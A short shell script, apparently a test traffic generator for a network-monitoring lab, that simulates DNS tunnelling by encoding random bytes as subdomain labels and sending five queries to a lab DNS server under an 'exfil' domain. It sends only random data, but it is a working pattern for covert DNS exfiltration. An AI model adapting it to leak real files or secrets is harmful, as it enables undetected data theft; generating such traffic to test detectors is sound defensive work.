#!/bin/sh
# DNS tunnelling (COULD): leak a "file" as long random-looking DNS names.
for i in 1 2 3 4 5; do
  chunk=$(head -c 30 /dev/urandom | base32 | tr -d '=' | tr 'A-Z' 'a-z' | head -c 45)
  dig +short +tries=1 +time=1 @172.16.0.68 "$chunk.$i.exfil.netguard.lab" >/dev/null
  sleep 0.5
done
echo "sent 5 tunnelled queries"
